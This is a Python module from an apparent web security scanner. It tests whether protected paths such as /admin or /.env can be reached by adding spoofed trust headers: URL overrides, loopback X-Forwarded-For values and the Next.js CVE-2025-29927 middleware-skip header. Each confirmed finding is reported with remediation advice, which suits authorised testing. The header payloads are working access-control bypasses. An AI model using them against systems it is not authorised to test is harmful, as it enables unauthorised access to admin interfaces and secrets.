# ============================================================
# modules/trust_header_scanner.py — Proxy trust-boundary header bypass
# Maps to: OWASP WSTG-ATHZ-02 (Bypassing Authorization Schema)
#          CWE-290 / CWE-807 / CWE-348
# ============================================================
#
# Evidence-first: a finding requires a resource that is DENIED (401/403) normally
# and ACCESSIBLE (2xx) once the trust header is added.
#
#   1. URL/path override  (X-Original-URL / X-Rewrite-URL / …)
#   2. IP allow-list spoof (X-Forwarded-For / X-Real-IP / … = 127.0.0.1)
#
# Speed: protected-path baselines are fetched concurrently.
# ============================================================

from __future__ import annotations

import asyncio
import logging

from core.config import ScanConfig
from core.models import Vulnerability
from core.tool_runner import run_tool

log = logging.getLogger("redscanner")

_CVSS: dict[str, float] = {"high": 7.5, "medium": 5.3}

_PROTECTED_PATHS = [
    "/admin", "/admin/", "/administrator", "/manager/html", "/console",
    "/server-status", "/server-info", "/metrics", "/actuator", "/actuator/env",
    "/api/admin", "/.env", "/.git/config", "/wp-admin/", "/internal",
]

_URL_OVERRIDE_HEADERS = [
    "X-Original-URL", "X-Rewrite-URL", "X-Original-URI", "X-Override-URL",
    "X-Forwarded-Uri",
]
_IP_TRUST_HEADERS = [
    "X-Forwarded-For", "X-Real-IP", "X-Client-IP", "True-Client-IP", "Forwarded",
]
_SPOOF_IP = "127.0.0.1"
_NONEXISTENT = "/redscanner-does-not-exist-9z1"
_DENY = {401, 403}
_REACHED = {200, 201, 202, 203, 206, 301, 302}
_MAX_TARGETS = 6
_CONCURRENCY = 8

# Next.js CVE-2025-29927: an internal, client-spoofable header skips middleware
# (and any auth it enforces). Value differs by version, so try the known forms.
_NEXTJS_HEADER = "x-middleware-subrequest"
_NEXTJS_VALUES = [
    "middleware",
    "src/middleware",
    "middleware:middleware:middleware:middleware:middleware",
    "pages/_middleware",
]


class TrustHeaderScanner:
    """Tests client-controlled trust headers for access-control bypass."""

    def __init__(self, config: ScanConfig):
        self.config = config

    async def run(self, targets: list[str]) -> list[Vulnerability]:
        seen: set[str] = set()
        bases: list[str] = []
        for target in targets:
            base = target if target.startswith("http") else f"http://{target}"
            base = base.rstrip("/")
            if base in seen:
                continue
            seen.add(base)
            bases.append(base)

        vulns: list[Vulnerability] = []
        for base in bases:
            vulns.extend(await self._audit_host(base))
        log.info("Trust-header scanner reported %s findings", len(vulns))
        return vulns

    async def _audit_host(self, base: str) -> list[Vulnerability]:
        vulns: list[Vulnerability] = []
        sem = asyncio.Semaphore(_CONCURRENCY)

        async def _status(path: str) -> tuple[str, int | None]:
            async with sem:
                status, _ = await self._fetch(f"{base}{path}")
            return path, status

        results = await asyncio.gather(*[_status(p) for p in _PROTECTED_PATHS])
        blocked: list[str] = []
        for path, status in results:
            if status in _DENY:
                blocked.append(path)
            if len(blocked) >= _MAX_TARGETS:
                break

        if not blocked:
            return vulns

        vulns.extend(await self._test_url_override(base, blocked))
        vulns.extend(await self._test_ip_trust(base, blocked))
        vulns.extend(await self._test_nextjs_middleware(base, blocked))
        return vulns

    async def _test_nextjs_middleware(self, base: str, blocked: list[str]) -> list[Vulnerability]:
        """Next.js CVE-2025-29927 — a spoofed x-middleware-subrequest header makes
        Next skip middleware, bypassing any auth it enforces. A denied path that
        becomes reachable with the header confirms it. One confirmed finding per
        host is enough signal."""
        vulns: list[Vulnerability] = []
        for path in blocked:
            for value in _NEXTJS_VALUES:
                status, _ = await self._fetch(f"{base}{path}", [f"{_NEXTJS_HEADER}: {value}"])
                if status in _REACHED:
                    vulns.append(Vulnerability(
                        vuln_type="nextjs_middleware_bypass",
                        severity="high",
                        url=f"{base}{path}",
                        parameter=_NEXTJS_HEADER,
                        payload=f"{_NEXTJS_HEADER}: {value}",
                        description=(
                            f"{path} is protected by Next.js middleware, but supplying the internal "
                            f"'{_NEXTJS_HEADER}' header makes Next skip middleware entirely (CVE-2025-29927), "
                            "reaching the resource without the auth/authorization the middleware enforces."
                        ),
                        remediation=(
                            "Upgrade Next.js (15.2.3 / 14.2.25 / 13.5.9 / 12.3.5+), strip the "
                            "x-middleware-subrequest header at the edge, and don't rely on middleware "
                            "as the only authorization gate — re-check in route handlers / server actions."
                        ),
                        evidence=f"Direct {path} denied; with '{_NEXTJS_HEADER}: {value}' → HTTP {status}",
                        tool="trust_header_scanner",
                        cve_id="CVE-2025-29927",
                        cwe_id="CWE-285",
                        cvss_score=_CVSS["high"],
                    ))
                    return vulns  # one confirmed bypass per host is enough
        return vulns

    async def _test_url_override(self, base: str, blocked: list[str]) -> list[Vulnerability]:
        vulns: list[Vulnerability] = []
        root = f"{base}/"
        root_status, root_len = await self._fetch(root)

        for header in _URL_OVERRIDE_HEADERS:
            probe_status, probe_len = await self._fetch(root, [f"{header}: {_NONEXISTENT}"])
            processed = probe_status is not None and (
                probe_status != root_status or _differs(probe_len, root_len)
            )
            if not processed:
                continue

            for path in blocked:
                status, length = await self._fetch(root, [f"{header}: {path}"])
                if status in _REACHED and _differs(length, root_len) and _differs(length, probe_len):
                    vulns.append(Vulnerability(
                        vuln_type="access_control_bypass_header",
                        severity="high",
                        url=f"{base}{path}",
                        parameter=header,
                        payload=f"{header}: {path}",
                        description=(
                            f"Access control on {path} is enforced at the front end but the back end "
                            f"honours the client-supplied '{header}' header to choose the real path. "
                            f"Requesting an allowed URL with '{header}: {path}' reaches the protected "
                            "resource, bypassing the proxy-level restriction."
                        ),
                        remediation=(
                            f"Strip '{header}' at the edge/proxy and never derive the routed path from a "
                            "client header. Enforce authorization in the application itself, not only at "
                            "the proxy."
                        ),
                        evidence=(
                            f"GET / with '{header}: {path}' → HTTP {status} (len~{length}); "
                            f"direct {path} is denied; '{header}: {_NONEXISTENT}' → HTTP {probe_status}"
                        ),
                        tool="trust_header_scanner",
                        cwe_id="CWE-290",
                        cvss_score=_CVSS["high"],
                    ))
                    break
            else:
                continue
            break
        return vulns

    async def _test_ip_trust(self, base: str, blocked: list[str]) -> list[Vulnerability]:
        vulns: list[Vulnerability] = []
        for path in blocked:
            for header in _IP_TRUST_HEADERS:
                if header == "Forwarded":
                    value = f"Forwarded: for={_SPOOF_IP}"
                else:
                    value = f"{header}: {_SPOOF_IP}"
                status, length = await self._fetch(f"{base}{path}", [value])
                if status in _REACHED:
                    vulns.append(Vulnerability(
                        vuln_type="ip_trust_header_bypass",
                        severity="high",
                        url=f"{base}{path}",
                        parameter=header,
                        payload=value,
                        description=(
                            f"{path} is restricted (denied on a normal request) but becomes accessible "
                            f"when '{value}' is supplied. The server trusts a client-controlled header "
                            "as the source IP for its allow-list, so any attacker can spoof an "
                            "internal/loopback origin and reach the resource."
                        ),
                        remediation=(
                            "Do not use X-Forwarded-For / X-Real-IP / Forwarded for access decisions "
                            "unless the header is set by a trusted proxy and stripped from inbound "
                            "client requests. Prefer the real transport source IP and enforce "
                            "authentication, not IP alone."
                        ),
                        evidence=f"Direct {path} denied; with '{value}' → HTTP {status} (len~{length})",
                        tool="trust_header_scanner",
                        cwe_id="CWE-290",
                        cvss_score=_CVSS["high"],
                    ))
                    break
        return vulns

    async def _fetch(self, url: str, extra_headers: list[str] | None = None) -> tuple[int | None, int]:
        t = min(self.config.timeout, 12)
        cmd = ["curl", "-s", "-i", "-A", "Mozilla/5.0", "--max-time", str(t)]
        for h in (extra_headers or []):
            cmd += ["-H", h]
        cmd.append(url)
        result = await run_tool(cmd, timeout=t + 5, quiet=True)
        out = result.get("stdout") or ""
        if not out:
            return None, 0
        head, _, body = out.partition("\r\n\r\n")
        if not body and "\n\n" in out:
            head, _, body = out.partition("\n\n")
        status: int | None = None
        for line in head.splitlines():
            s = line.strip()
            if s.upper().startswith("HTTP/"):
                parts = s.split()
                if len(parts) >= 2 and parts[1].isdigit():
                    status = int(parts[1])
        return status, len(body)


def _differs(a: int, b: int) -> bool:
    return abs(a - b) > 32
